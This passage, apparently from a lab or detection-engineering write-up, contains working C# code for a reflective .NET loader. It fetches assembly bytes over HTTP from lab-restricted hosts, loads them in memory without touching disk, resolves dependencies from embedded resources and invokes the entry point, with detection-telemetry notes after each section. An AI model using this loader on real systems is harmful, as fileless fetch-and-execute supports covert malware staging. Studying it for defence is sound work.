            // 上游调用链对照：WebClient.DownloadData 一次性把响应体读入 byte[]。
            // .NET Framework 4.8 未过时；.NET 6+ 标 SYSLIB0014，仅在显式宏下抑制告警做对照。
// .NET 6+ 强制启用该对照分支时用 pragma 抑制 SYSLIB0014 过时告警。
#pragma warning disable SYSLIB0014
            // using 确保请求结束后释放 WebClient 连接资源。
            using (WebClient wc = new WebClient())
            {
                // 15 秒超时，避免回环服务无响应时长时间挂起。
                wc.Timeout = 15000;
                // 捕获网络异常后先写日志再重新抛出，保持上层错误归一流程。
                try
                {
                    // 一次性下载响应体；与 HttpClient 分支只替换「取字节」这一段，Assembly.Load 与反射调用不变。
                    byte[] downloaded = wc.DownloadData(uri);
                    // 空响应或超过 64 MiB 按 E_VERIFY 拒绝，不交给 Assembly.Load。
                    if (downloaded.Length == 0 || downloaded.Length > MaxAssemblyBytes)
                        throw new InvalidDataException("E_VERIFY: HTTP assembly size out of range");
                    // 返回长度合规的响应字节。
                    return downloaded;
                }
                // 网络层异常统一记 http.fetch.failed（E_NET）并附带脱敏地址与耗时。
                catch (WebException ex)
                { Log("ERROR", "http.fetch.failed", 2, "WebClient.DownloadData failed", "E_NET: " + ex.Status,
                      remoteAddr, null, ElapsedMs(t0)); throw; }
            }
// 恢复 SYSLIB0014 告警状态，限定抑制范围。
#pragma warning restore SYSLIB0014
// .NET 6+ 默认分支：HttpClient + ResponseHeadersRead + 分块校验。
#else
            // .NET 6+ 替代：HttpClient + ResponseHeadersRead 先查 Content-Length 再分块流式读取，
            // 只替换「取字节」一段，Assembly.Load 与反射调用不变。
            // using 确保 HttpClient 释放底层连接句柄。
            using (HttpClient http = new HttpClient())
            {
                // 15 秒超时涵盖响应头与响应体读取。
                http.Timeout = TimeSpan.FromSeconds(15);
                // ResponseHeadersRead 先只取响应头，避免一次性缓冲无界响应体。
                using (HttpResponseMessage resp = http.GetAsync(uri, HttpCompletionOption.ResponseHeadersRead).GetAwaiter().GetResult())
                {
                    // 非 2xx 状态抛 HttpRequestException，由 Main 的 ExitCodeFor 归退出码 2。
                    resp.EnsureSuccessStatusCode();
                    // 读取服务器声明的 Content-Length 以提前拦截超大响应。
                    long? declared = resp.Content.Headers.ContentLength;
                    // 声明长度非正或超过 64 MiB 时提前拒绝，避免后续读取浪费资源。
                    if (declared.HasValue && (declared.Value <= 0 || declared.Value > MaxAssemblyBytes))
                        throw new InvalidDataException("E_VERIFY: declared Content-Length out of range");
                    // 获取只读响应流并用 using 保证释放。
                    using (Stream s = resp.Content.ReadAsStreamAsync().GetAwaiter().GetResult())
                        // 复用 ReadStreamCapped 逐块校验实际字节数，防止声明长度不可信。
                        return ReadStreamCapped(s);
                }
            }
// 条件编译结束。
#endif
        }
```
条件：见卡头前提；本段另需 `<ASSEMBLY_URL>` 已由 `IsLabHttpUrl` 限定为回环/私网 http(s) 且不含凭据与 query；.NET Framework 4.8 走 `WebClient`，.NET 6+ 默认走 `HttpClient`。
检测/噪声：产生回环 DNS/TCP/HTTP 连接与 Sysmon 3 网络事件，响应体以 `MZ` 开头且可含 CLR 数据目录；日志 `remote_addr` 仅记 `IP:端口`，不记完整 URL 或响应内容。

### 9. 依赖解析回调注册与注销

`RegisterResolveHandler` 扫描自身嵌入资源，建立「全名 / 去扩展名简单名 → 资源全名」的不区分大小写索引，并按运行时挂载 `AppDomain.CurrentDomain.AssemblyResolve` 或 `AssemblyLoadContext.Default.Resolving`。输入为 `Config`（保证所选资源名入索引），无返回值；回调在 `Main` 的 `finally` 中由 `UnregisterResolveHandler` 用同一委托实例 `-=` 注销，幂等且无失败分支。

```csharp
// DotNet反射加载器.cs 第 9/15 段：依赖解析回调注册与注销
        // ---------------------- 依赖解析回调与运行时差异 ----------------------
        // RegisterResolveHandler：建立嵌入资源别名索引并挂载当前进程的依赖解析回调。
        // 输入 Config（其 ResourceName 会被补入索引），无返回值；按 CSKF_NETFX 条件选择 AppDomain.CurrentDomain.AssemblyResolve 或 AssemblyLoadContext.Default.Resolving。
        // 无失败分支；必须在主程序集加载和入口调用之前注册，并由 Main 的 finally 调用 UnregisterResolveHandler 注销，避免回调闭包长期持有资源映射。
        private static void RegisterResolveHandler(Config cfg)
        {
            // 嵌入资源名与右端去 .dll/.exe 的简单名都映射到资源全名；依赖按简单名查找，不落盘。
            // 忽略大小写索引，兼容程序集显示名与资源别名在大小写上的差异。
            _resourceIndex = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            // 从当前执行程序集读取清单资源列表。
            Assembly self = Assembly.GetExecutingAssembly();
            // 取出全部嵌入资源全名。
            string[] names = self.GetManifestResourceNames();
            // 逐资源建立全名与简单名两类键。
            for (int i = 0; i < names.Length; i++)
            {
                // n 为资源全名，tail 用于推导去扩展名简单名。
                string n = names[i], tail = n;
                // 全名始终直接映射到自身，保证按资源全名打开流时精确命中。
                _resourceIndex[n] = n;
                // 从最后一个点号后取末段，用于剥离可能的命名空间前缀。
                int dot = tail.LastIndexOf('.');
                // 存在点号时截取末段文件名。
                if (dot >= 0) tail = tail.Substring(dot + 1);
                // 仅对以 .dll/.exe 结尾的末段去扩展名，得到程序集简单名。
                if (tail.EndsWith(".dll", StringComparison.OrdinalIgnoreCase) ||
                    tail.EndsWith(".exe", StringComparison.OrdinalIgnoreCase)) tail = tail.Substring(0, tail.Length - 4);
                // 简单名首次出现时登记，避免后续同名资源覆盖全名映射。
                if (tail.Length > 0 && !_resourceIndex.ContainsKey(tail)) _resourceIndex[tail] = n;
            }
            // 把配置指定的 <RESOURCE_NAME> 也纳入索引，保证 --source resource 分支可直接命中。
            if (!_resourceIndex.ContainsKey(cfg.ResourceName)) _resourceIndex[cfg.ResourceName] = cfg.ResourceName;
// .NET Framework 4.8 分支：挂载进程全局 AppDomain 解析事件。
#if CSKF_NETFX
            // 保存同一委托实例供注销时精确 -=。
            _resolveHandler = new ResolveEventHandler(OnAssemblyResolve);
            // 在主程序集加载前挂载，JIT 解析依赖时才能命中嵌入资源。
            AppDomain.CurrentDomain.AssemblyResolve += _resolveHandler;
// .NET 6+ 分支：挂载默认 AssemblyLoadContext 的 Resolving 事件。
#else
            // .NET 6+ AppDomain.CurrentDomain.AssemblyResolve 仅作 ALC 解析后的兜底，故挂 Default.Resolving。
            // 用与 OnResolving 签名一致的委托实例保存引用。
            _resolveHandler = new Func<AssemblyLoadContext, AssemblyName, Assembly>(OnResolving);
            // Default.Resolving 在当前进程默认加载上下文中解析缺失依赖。
            AssemblyLoadContext.Default.Resolving += _resolveHandler;
// 条件编译结束。
#endif
            // DEBUG 级记录回调注册完成。
            Log("DEBUG", "resolve.registered", 0, "dependency resolve handler registered", null, null, null, null);
        }

        // UnregisterResolveHandler：注销依赖解析回调并释放委托引用，供 Main 的 finally 调用。
        // 无入参、无返回值；_resolveHandler 为 null 时幂等返回。
        // 失败分支无；用注册时保存的同一委托实例 -=，否则事件无法解除。
        private static void UnregisterResolveHandler()
        {
            // 尚未注册或已注销时直接返回，保证重复调用安全。
            if (_resolveHandler == null) return;
// .NET Framework 4.8 注销分支。
#if CSKF_NETFX
            // 用同一委托实例解除 AppDomain 事件订阅。
            AppDomain.CurrentDomain.AssemblyResolve -= _resolveHandler;
// .NET 6+ 注销分支。
#else
            // 用同一委托实例解除 AssemblyLoadContext.Default.Resolving 订阅。
            AssemblyLoadContext.Default.Resolving -= _resolveHandler;
// 条件编译结束。
#endif
            // 清空静态委托引用，便于 GC 回收闭包。
            _resolveHandler = null;
            // DEBUG 级记录回调已注销。
            Log("DEBUG", "resolve.unregistered", 0, "dependency resolve handler unregistered", null, null, null, null);
        }
```
条件：见卡头前提；回调须在主程序集 `Assembly.Load` 之前注册、在入口调用完成后注销；.NET Framework 与 .NET 6+ 使用不同事件，源码按 `CSKF_NETFX` 条件编译。
检测/噪声：无独立行为，随主流程（Main 入口与主流程编排）触发；仅在当前进程内挂/卸托管事件，只写 `resolve.registered`/`resolve.unregistered` 两条 DEBUG 日志，不产生外部遥测。

### 10. OnAssemblyResolve/OnResolving 与资源依赖解析

两个适配器分别把 .NET Framework 的 `ResolveEventArgs.Name` 与 .NET 6+ 的 `AssemblyName.FullName` 交给 `ResolveFromResources`；后者提取简单名查索引、按 64 MiB 上限读取资源字节并 `Assembly.Load(depBytes)`，随后清空临时字节数组。输入为程序集显示名，输出为已加载 `Assembly` 或 `null`；深度达 8、未命中、流缺失或加载异常均返回 `null` 让 CLR 走默认探测，绝不在回调内抛异常。

```csharp
// DotNet反射加载器.cs 第 10/15 段：OnAssemblyResolve/OnResolving 与资源依赖解析
// OnAssemblyResolve / OnResolving：两个运行时的事件适配器，把显示名交给统一解析函数。
// 输入分别为 ResolveEventArgs 或 (AssemblyLoadContext, AssemblyName)，输出为已加载 Assembly 或 null；找不到返回 null 让 CLR 继续默认探测，不在回调内抛异常。
#if CSKF_NETFX
        // .NET Framework 4.8 适配器：从 ResolveEventArgs.Name 取程序集显示名。
        private static Assembly OnAssemblyResolve(object sender, ResolveEventArgs args)
        // args 为 null 时传空串，由 ResolveFromResources 返回 null。
        { return ResolveFromResources(args != null ? args.Name : null); }
#else
        // .NET 6+ 适配器：从 AssemblyName.FullName 取显示名。
        private static Assembly OnResolving(AssemblyLoadContext ctx, AssemblyName name)
        // name 为 null 时传空串，交由统一逻辑返回 null。
        { return ResolveFromResources(name != null ? name.FullName : null); }
#endif

        // ResolveFromResources：按程序集简单名在嵌入资源索引中查找并加载依赖字节。
        // 输入 requestedName（显示名或全名），输出 Assembly 或 null；命中时资源流受 64 MiB 上限约束且加载后清空 depBytes。
        // 失败分支：重入深度达 8、空名、索引未命中、流缺失或 Assembly.Load 异常均记相应 DEBUG/WARN/ERROR 并返回 null，让 CLR 走默认绑定，绝不在回调中抛异常打断调用方。
        private static Assembly ResolveFromResources(string requestedName)
        {
            // 空请求直接返回 null，交由 CLR 默认探测。
            if (string.IsNullOrEmpty(requestedName)) return null;
            // 重入保护：依赖内部再次 Assembly.Load(byte[]) 时可能递归触发解析。
            // 达到 8 层上限即记 resolve.depth_limit 并返回 null，防止无限递归。
            if (_resolveDepth >= MaxResolveDepth)
            { Log("WARN", "resolve.depth_limit", 0, "resolve recursion limit reached",
                  "E_VERIFY: recursive resolution capped", null, null, null); return null; }
            // 默认以原始显示名作为简单名。
            string simpleName = requestedName;
            // 优先用 AssemblyName 解析出真正的简单名，避免版本/区域/公钥信息干扰查找。
            try { AssemblyName an = new AssemblyName(requestedName); if (an.Name != null) simpleName = an.Name; }
            // 显示名格式异常时退化为逗号前的名称文本并去除空白。
            catch (ArgumentException) { int c = requestedName.IndexOf(','); if (c > 0) simpleName = requestedName.Substring(0, c).Trim(); }
            // resourceName 接收索引命中的嵌入资源全名。
            string resourceName;
            // 索引为空或未命中时记 resolve.miss 并返回 null，让 CLR 继续默认探测。
            if (_resourceIndex == null || !_resourceIndex.TryGetValue(simpleName, out resourceName))
            { Log("DEBUG", "resolve.miss", 0, "dependency not in resource index: " + TrimForLog(simpleName, 120),
                  // 返回 null 让 CLR 走默认探测，勿在回调中抛异常。
                  null, null, null, null); return null; }  // 返回 null 让 CLR 走默认探测，勿在回调中抛异常
            // 进入重入计数保护区间。
            _resolveDepth++;
            // 把资源读取与加载包在 try/finally 中，确保深度计数一定回退。
            try
            {
                // 按资源全名打开嵌入资源流，using 保证关闭。
                using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream(resourceName))
                {
                    // 资源已入索引但流打不开时静默返回 null。
                    if (s == null) return null;
                    // 依赖同样按 64 MiB 上限流式读取。
                    byte[] depBytes = ReadStreamCapped(s);
                    // 依赖同样走字节加载，不写临时文件，也不触发 OS 文件映射。
                    Assembly resolved = Assembly.Load(depBytes);   // 依赖同样走字节加载，不写临时文件
                    // 加载后立即清空临时字节数组，减少内存中的程序集字节残留。
                    Array.Clear(depBytes, 0, depBytes.Length);
                    // 命中只记事件，不记录依赖程序集内容。
                    Log("INFO", "resolve.hit", 0, "dependency resolved from embedded resource", null, null, null, null);
                    // 返回已解析的依赖 Assembly 供 CLR 绑定。
                    return resolved;
                }
            }
            // 回调内任何异常都吞掉并记 resolve.failed WARN，防止打断主加载链。
            catch (Exception ex)
            { Log("WARN", "resolve.failed", 0, "dependency load failed: " + ex.GetType().Name,
                  null, null, null, null); return null; }
            // 无论成功、失败或异常都递减重入计数。
            finally { _resolveDepth--; }
        }
```
条件：见卡头前提；依赖须以嵌入资源形式随同编译，且依赖字节为合法托管 PE；按线程静态深度计数防止递归加载超过 8 层。
检测/噪声：命中时产生 `resolve.hit` INFO 日志与 CLR 依赖程序集加载事件；未命中或异常记 `resolve.miss`/`resolve.depth_limit`/`resolve.failed` 并返回 `null`，不落盘临时 DLL。

### 11. RunSelftest 离线头部与入口元数据校验

`RunSelftest` 先调用 `CheckPeCliHeader` 静态校验 PE/CLI 与 `BSJB` 签名，再 `Assembly.Load(imageBytes)` 读取 `Assembly.EntryPoint` 或指定类型/方法的 `MethodBase` 元数据并记录 `selftest.entry.metadata`。输入为字节数组与 `Config`，输出 0 表示通过、1 表示入口类型/方法缺失、3 表示头部非法、2 表示其他异常；全程不调用 `EntryPoint.Invoke` 或 `Activator.CreateInstance`。

```csharp
// DotNet反射加载器.cs 第 11/15 段：RunSelftest 离线头部与入口元数据校验
        // ---------------------- --selftest：只校验输入与入口元数据 ----------------------
        // RunSelftest：离线校验 PE/CLI 头与目标入口的 MethodBase 元数据。
        // 输入 imageBytes 与 Config，输出 selftest.header/selftest.loaded/selftest.entry.metadata 等日志，返回 0 通过、1 入口缺失、3 头部非法、2 其他异常。
        // 不调用 EntryPoint.Invoke 或 Activator.CreateInstance；但 Assembly.Load 仍会进入 CLR，.NET 5+ 模块初始化器可能在加载阶段运行，因此输入必须是自备无害程序集。
        private static int RunSelftest(byte[] imageBytes, Config cfg)
        {
            // 计时起点供各 selftest.* 事件的 duration_ms 使用。
            long t0 = NowTicks();
            // 先做不进入 CLR 的静态 PE/CLI 与 BSJB 元数据签名校验。
            string peErr = CheckPeCliHeader(imageBytes);
            // 静态校验失败直接归 E_VERIFY(3)，不调用 Assembly.Load。
            if (peErr != null)
            // selftest.header 失败事件附带静态校验原因与字节数、耗时。
            { Log("ERROR", "selftest.header", 3, "PE/CLI header check failed", "E_VERIFY: " + peErr,
                  null, imageBytes.Length, ElapsedMs(t0)); return 3; }
            // 头部通过后记录校验成功事件。
            Log("INFO", "selftest.header", 0, "PE/CLI header and BSJB metadata signature verified",
                null, null, imageBytes.Length, ElapsedMs(t0));
            // Assembly.Load 不执行 EntryPoint，但 .NET 5+ 模块初始化器可能在加载阶段运行；输入须自备无害。
            // 把后续元数据读取包在 try 中，异常统一走 LogAndExit。
            try
            {
                // 以字节数组加载进当前进程，仅用于读取元数据。
                Assembly asm = Assembly.Load(imageBytes);
                // selftest.loaded 只记录简单名、字节数与耗时。
                Log("INFO", "selftest.loaded", 0, "selftest loaded metadata: " + SafeAssemblyName(asm),
                    null, null, imageBytes.Length, ElapsedMs(t0));
                // 默认入口取 Assembly.EntryPoint（可执行程序集的 Main）。
                MethodBase entry = asm.EntryPoint;
                // 显式给出类型或方法时，改为按 <ENTRY_TYPE>/<ENTRY_METHOD> 查找。
                if (cfg.EntryType.Length > 0 || cfg.EntryMethod.Length > 0)
                {
                    // 不抛异常、不忽略大小写地检索目标类型。
                    Type t = asm.GetType(cfg.EntryType, false, false);
                    // 类型不存在记 selftest.entry 并返回 1（E_NOT_FOUND）。
                    if (t == null)
                    { Log("ERROR", "selftest.entry", 1, "entry type not found", "E_NOT_FOUND: entry_type",
                          null, null, ElapsedMs(t0)); return 1; }
                    // 同时覆盖公有/非公有与静态/实例方法。
                    BindingFlags flags = BindingFlags.Public | BindingFlags.NonPublic |
                                         BindingFlags.Static | BindingFlags.Instance;
                    // 未指定方法名时取类型上的 Main，否则取 <ENTRY_METHOD>。
                    entry = cfg.EntryMethod.Length == 0 ? t.GetMethod("Main", flags) : t.GetMethod(cfg.EntryMethod, flags);
                }
                // 既无 Assembly.EntryPoint 也未找到指定方法，退出 1。
                if (entry == null)
                { Log("ERROR", "selftest.entry", 1, "no EntryPoint and no entry_type given",
                      "E_NOT_FOUND: no entry metadata", null, null, ElapsedMs(t0)); return 1; }
                // 只读取 MethodBase 元数据（声明类型、名称、静态性、形参个数），不构造参数、不 Invoke。
                // 声明类型未知时用 ? 占位，避免日志字段为空。
                string owner = entry.DeclaringType != null ? entry.DeclaringType.FullName : "?";
                // entry metadata 事件显式标记 invoked=false，便于与正常模式日志区分。
                Log("INFO", "selftest.entry.metadata", 0, "entry metadata: " +
                    TrimForLog(owner, 120) + "." + TrimForLog(entry.Name, 120) +
                    ", static=" + (entry.IsStatic ? "true" : "false") +
                    ", params=" + entry.GetParameters().Length.ToString(CultureInfo.InvariantCulture) +
                    ", invoked=false", null, null, null, ElapsedMs(t0));
                // 元数据检查全部通过，返回 0。
                return 0;
            }
            // 加载或元数据读取异常统一解包并按类型映射退出码。
            catch (Exception ex)
            { return LogAndExit("selftest.entry", "selftest metadata check failed", ex, null, imageBytes.Length, ElapsedMs(t0)); }
        }
```
条件：见卡头前提；`--selftest` 仍会调用 `Assembly.Load(byte[])`，.NET 5+ 模块初始化器可能在加载阶段运行，故输入仍须为自备无害程序集；若需完全不进入 CLR 可只保留 `CheckPeCliHeader`。
检测/噪声：产生 CLR 程序集加载事件与 `selftest.*` 自产日志，但不产生 `entry.invoke`、入口方法 JIT 或跨进程事件；不写本地文件。

### 12. PE/CLI 头静态校验与小端读取

`CheckPeCliHeader` 顺序校验 `MZ`、`e_lfanew`、`PE\0\0`、可选头 Magic（0x10B/0x20B）、数据目录第 14 项 CLR 头、节表 RVA 换算与 `BSJB` 元数据签名；`RvaToFileOffset` 遍历节表把 RVA 转为文件偏移，两个小端读取函数按字节拼装整数。输入为只读字节缓冲，返回 `null` 表示校验通过或中文错误原因，偏移越界返回 -1；不执行任何代码。

```csharp
// DotNet反射加载器.cs 第 12/15 段：PE/CLI 头静态校验与小端读取
        // 静态校验 MZ → e_lfanew → PE\0\0 → 可选头数据目录第 14 项（CLR 头）→ 节表 RVA 换算 → BSJB。
        // CheckPeCliHeader：只读校验字节缓冲是否为合法托管 PE/CLI 映像。
        // 输入 d 为完整程序集字节，返回 null 表示通过或中文错误原因字符串；不执行任何代码、不修改缓冲。
        // 失败分支：DOS/NT/可选头签名、CLR 数据目录、RVA 映射或 BSJB 签名不符时返回对应原因，由 RunSelftest 归 E_VERIFY(3)。
        private static string CheckPeCliHeader(byte[] d)
        {
            // 至少容纳完整 0x40 字节 DOS 头且起始两字节为 MZ（0x5A4D）。
            if (d.Length < 0x40 || d[0] != 'M' || d[1] != 'Z') return "missing MZ signature";
            // DOS 头 +0x3C 的 e_lfanew 指向 PE 签名偏移。
            int peOff = ReadInt32Le(d, 0x3C);
            // 拒绝落在 DOS 头内或 NT 签名与 COFF 头（24 字节）被截断的偏移。
            if (peOff < 0x40 || peOff + 24 > d.Length) return "invalid e_lfanew";
            // 校验 PE\0\0 四字节签名。
            if (d[peOff] != 'P' || d[peOff + 1] != 'E' || d[peOff + 2] != 0 || d[peOff + 3] != 0)
                return "missing PE signature";
            // NT 签名 4 字节加 COFF 头 20 字节后即可选头起点。
            int opt = peOff + 24;
            // 至少能读出 2 字节 Magic 才继续。
            if (opt + 2 > d.Length) return "truncated COFF header";
            // 读取可选头 Magic 区分 PE32 与 PE32+。
            ushort magic = ReadUInt16Le(d, opt);
            // 仅接受 0x10B（PE32）与 0x20B（PE32+），其余拒绝。
            if (magic != 0x10B && magic != 0x20B) return "unknown optional header magic";
            // PE32+ 数据目录偏移 112，PE32 为 96，按 Magic 区分。
            int dataDir = opt + (magic == 0x20B ? 112 : 96);   // PE32+ 数据目录偏移 112，PE32 为 96
            // 16 项目录每项 8 字节须完整落在缓冲内。
            if (dataDir + 16 * 8 > d.Length) return "truncated data directory";
            // 第 14 项为 CLR 头目录，读取其 RVA 与大小。
            int cliRva = ReadInt32Le(d, dataDir + 14 * 8), cliSize = ReadInt32Le(d, dataDir + 14 * 8 + 4);
            // RVA 为 0 或小于 IMAGE_COR20_HEADER 的 0x48 字节即非托管程序集。
            if (cliRva == 0 || cliSize < 0x48) return "no CLI header (not a managed assembly)";
            // 用节表把 CLR 头 RVA 换算为文件偏移。
            int cliOff = RvaToFileOffset(d, cliRva);
            // 映射失败或 CLR 头在文件内被截断时拒绝。
            if (cliOff < 0 || cliOff + 0x48 > d.Length) return "CLI header RVA cannot be mapped";
            // CLI 头 +8 为 Metadata RVA，同样换算为文件偏移。
            int mdOff = RvaToFileOffset(d, ReadInt32Le(d, cliOff + 8));   // CLI 头 +8 为 Metadata RVA
            // 元数据 RVA 不可映射或不足 4 字节时拒绝。
            if (mdOff < 0 || mdOff + 4 > d.Length) return "metadata RVA cannot be mapped";
            // 校验 BSJB 元数据签名；全部通过返回 null。
            return (d[mdOff] == 'B' && d[mdOff + 1] == 'S' && d[mdOff + 2] == 'J' && d[mdOff + 3] == 'B')
                ? null : "missing BSJB metadata signature";
        }
        // RvaToFileOffset：遍历节表将 RVA 换算为文件偏移。
        // 输入 d 与 rva，返回文件偏移或 -1；节跨度取 VirtualSize 与 SizeOfRawData 的较大者。
        // 失败分支：节表越界、未命中任何节或换算结果超出缓冲时返回 -1，由 CheckPeCliHeader 转为 E_VERIFY。
        private static int RvaToFileOffset(byte[] d, int rva)
        {
            // e_lfanew +4 为 COFF 头起点。
            int peOff = ReadInt32Le(d, 0x3C), coff = peOff + 4;
            // 节表起点 = COFF 头 + 20 字节 + SizeOfOptionalHeader（COFF +16）。
            int sections = coff + 20 + ReadUInt16Le(d, coff + 16);   // 节表 = COFF 头 + SizeOfOptionalHeader
            // NumberOfSections 位于 COFF 头 +2。
            int count = ReadUInt16Le(d, coff + 2);
            // 逐节比对 RVA 是否落在该节虚拟跨度内。
            for (int i = 0; i < count; i++)
            {
                // 每节节头固定 40 字节。
                int sh = sections + i * 40;
                // 节表条目越出缓冲即视为损坏映像。
                if (sh + 40 > d.Length) return -1;
                // 读取 VirtualSize（+8）与 VirtualAddress（+12）。
                int vsize = ReadInt32Le(d, sh + 8), vaddr = ReadInt32Le(d, sh + 12);
                // 读取 SizeOfRawData（+16）与 PointerToRawData（+20）。
                int rawSize = ReadInt32Le(d, sh + 16), rawPtr = ReadInt32Le(d, sh + 20);
                // 命中条件为 rva 落在 [VirtualAddress, VirtualAddress + max(VirtualSize, SizeOfRawData))。
                if (rva >= vaddr && rva < (long)vaddr + Math.Max(vsize, rawSize))
                // 以 64 位计算 rawPtr + (rva - vaddr) 并做范围检查，避免 32 位溢出。
                { long off = (long)rawPtr + (rva - vaddr); return off >= 0 && off < d.Length ? (int)off : -1; }
            }
            // 未命中任何节，返回 -1。
            return -1;
        }
        // ReadInt32Le：按小端从偏移 o 读取 4 字节有符号整数；调用方保证 o+4 在范围内，无失败分支。
        private static int ReadInt32Le(byte[] d, int o) { return d[o] | (d[o + 1] << 8) | (d[o + 2] << 16) | (d[o + 3] << 24); }
        // ReadUInt16Le：按小端从偏移 o 读取 2 字节无符号整数；调用方保证 o+2 在范围内，无失败分支。
        private static ushort ReadUInt16Le(byte[] d, int o) { return (ushort)(d[o] | (d[o + 1] << 8)); }
```
条件：见卡头前提；本段为纯内存只读解析，输入须已由 `ReadAssemblyBytes` 限制为 1 B–64 MiB，调用方须保证小端读取偏移在缓冲范围内。
检测/噪声：无独立行为，随主流程（RunSelftest 离线头部与入口元数据校验）触发；不产生文件、进程或网络事件。

### 13. InvokeEntry 与 BuildInvokeArgs 入口调用

`InvokeEntry` 按 `--mode` 与 `<ENTRY_TYPE>` 决定走 `Assembly.EntryPoint` 还是 `GetType` + `Activator.CreateInstance`，经 `BuildInvokeArgs` 构造 `object[]` 后调用 `target.Invoke`，并把 `int` 返回值限定在 0–4（越界归 2）。输入为已加载 `Assembly` 与 `Config`，输出 0–4 退出码与 `entry.*` 日志；类型/方法/EntryPoint 缺失归 1、签名不受支持归 3、入口异常由 `LogAndExit` 解包映射，`finally` 释放 `IDisposable` 实例。

```csharp
// DotNet反射加载器.cs 第 13/15 段：InvokeEntry 与 BuildInvokeArgs 入口调用
        // ---------------------- 入口调用：EntryPoint.Invoke 与 Activator 对照 ----------------------
        // InvokeEntry：确定入口方法、构造参数并执行反射调用，归一入口返回码。
        // 输入已加载 Assembly 与 Config，输出 D02 退出码 0–4 及 entry.invoke/entry.invoked 日志；int 返回值透传 0–4，其他返回值视为 0，越界归 2。
        // 失败分支：类型/方法/EntryPoint 缺失返回 1，签名不受支持返回 3，Activator.CreateInstance 与入口异常由 LogAndExit 解包映射；finally 释放 IDisposable 实例，Dispose 失败只记 WARN。
        private static int InvokeEntry(Assembly asm, Config cfg)
        {
            // 计时起点供 entry.invoked 的 duration_ms 使用。
            long t0 = NowTicks();
            // target 为待调用 MethodBase，onInstance 与 instance 记录是否需要实例及实例引用。
            MethodBase target = null;
            // onInstance 标记目标方法是否为实例方法。
            bool onInstance = false;
            // instance 保存 Activator.CreateInstance 创建的对象，供 finally 释放。
            object instance = null;
            // 把入口定位、参数构造与调用包在 try/finally 中，确保实例总能释放。
            try
            {
                // 默认分支优先取 Assembly.EntryPoint（Main）；--mode instance 或显式指定类型/方法时
                // 改用 GetType + GetMethod，并用 Activator.CreateInstance 建实例（要求公共无参构造；
                // 接口变体的跨 ALC 类型标识问题见正文第 4 条）。
                // 包含公有/非公有与静态/实例方法的检索标志。
                BindingFlags flags = BindingFlags.Public | BindingFlags.NonPublic |
                                     BindingFlags.Static | BindingFlags.Instance;
                // 显式类型或对照模式走 GetType 分支，不依赖 Assembly.EntryPoint。
                if (cfg.Mode == "instance" || cfg.EntryType.Length > 0)
                {
                    // 按类型全名检索，不抛异常、不忽略大小写。
                    Type t = asm.GetType(cfg.EntryType, false, false);
                    // 类型不存在记 entry.type_missing 并返回 1（E_NOT_FOUND）。
                    if (t == null)
                    { Log("ERROR", "entry.type_missing", 1, "entry type not found", "E_NOT_FOUND: entry_type",
                          null, null, ElapsedMs(t0)); return 1; }
                    // 把方法查找与实例创建包在 try 中，统一映射异常。
                    try
                    {
                        // 指定方法名时取 <ENTRY_METHOD>，否则取类型上的 Main。
                        target = cfg.Mode == "instance" || cfg.EntryMethod.Length > 0
                            ? t.GetMethod(cfg.EntryMethod, flags) : t.GetMethod("Main", flags);
                        // 方法未找到记 entry.method_missing 并返回 1。
                        if (target == null)
                        { Log("ERROR", "entry.method_missing", 1, "entry method not found",
                              "E_NOT_FOUND: entry_method", null, null, ElapsedMs(t0)); return 1; }
                        // 非静态方法需要先创建类型实例才能 Invoke。
                        onInstance = !target.IsStatic;
                        // 通过公共无参构造创建实例；无匹配构造会抛 MissingMethodException（退出 1）。
                        if (onInstance) instance = Activator.CreateInstance(t);   // 公共无参构造
                    }
                    // 查找或实例化异常统一解包并记录 instance.create.failed。
                    catch (Exception ex)
                    { return LogAndExit("instance.create.failed", "Activator.CreateInstance failed", ex, null, null, ElapsedMs(t0)); }
                }
                // 默认 entrypoint 模式使用程序集元数据中的 Assembly.EntryPoint。
                else target = asm.EntryPoint;
                // 类库无 EntryPoint 且未给 <ENTRY_TYPE> 时记 entry.missing 并返回 1。
                if (target == null)
                { Log("ERROR", "entry.missing", 1, "no EntryPoint and no entry_type", "E_NOT_FOUND: no EntryPoint",
                      null, null, ElapsedMs(t0)); return 1; }

                // 参数数组按形参位置构造；其它签名直接拒绝，不做隐式类型转换。
                // 按目标方法签名生成 object[]，使形参与实参位置一一对应；签名不受支持时抛 ArgumentException（3）。
                object[] args = BuildInvokeArgs(target, cfg.EntryArgs);
                // 调用前记录目标类型、方法名与模式，不记录参数内容。
                Log("INFO", "entry.invoke", 0,
                    "calling " + (target.DeclaringType != null ? target.DeclaringType.FullName : "?") +
                    "." + target.Name + " (mode=" + cfg.Mode + ")", null, null, null, null);
                // 静态方法 obj 传 null；被调异常统一由外层 catch 解包 TargetInvocationException。
                // 静态方法 obj 传 null、实例方法传已创建的实例；目标抛出的异常会被包装为 TargetInvocationException。
                object result = target.Invoke(onInstance ? instance : null, args);
                // 仅当返回值为 int 时作为退出码透传，void/其他返回类型视为 0。
                int rc = result is int ? (int)result : 0;
                // 入口返回的非 0-4 整数归 E_INTERNAL(2)，避免非法进程退出码。
                if (rc < 0 || rc > 4) rc = 2;   // 入口返回非 0-4 的整数归 E_INTERNAL
                // 只记录返回类型名与越界原因，不打印返回值或载荷内容。
                Log("INFO", "entry.invoked", rc, "entry returned " + (result == null ? "void/null" : result.GetType().Name),
                    rc == 2 && (result is int) ? "E_INTERNAL: entry returned out-of-range code" : null,
                    null, null, ElapsedMs(t0));
                // 返回归一化后的 0-4 退出码。
                return rc;
            }
            // 无论调用成功或失败都尝试释放由本函数创建的实例；仅当实例实现 IDisposable 时才调用 Dispose。
            finally
            { IDisposable disp = instance as IDisposable;
              // 进入非空实例分支，确保只对成功创建的实例执行释放。
              if (disp != null)
              // Dispose 抛异常时只记 WARN 与异常类型名，不能掩盖入口返回结果。
              { try { disp.Dispose(); } catch (Exception ex) { Log("WARN", "instance.dispose", 0,
                    "instance Dispose failed: " + ex.GetType().Name, null, null, null, null); } } }
        }

        // BuildInvokeArgs：按目标方法的形参签名构造反射调用参数数组。
        // 输入 MethodBase 与 <ENTRY_ARGS> 文本，输出 object[]；仅支持 ()、(string)、(string[]) 三种签名。
        // 失败分支：其他形参个数或类型抛 ArgumentException（E_VERIFY，退出 3）；无参入口但提供了 entryArgs 时只记 WARN 并忽略。
        private static object[] BuildInvokeArgs(MethodBase method, string entryArgs)
        {
            // 读取目标方法的形参列表以决定参数数组形状。
            ParameterInfo[] ps = method.GetParameters();
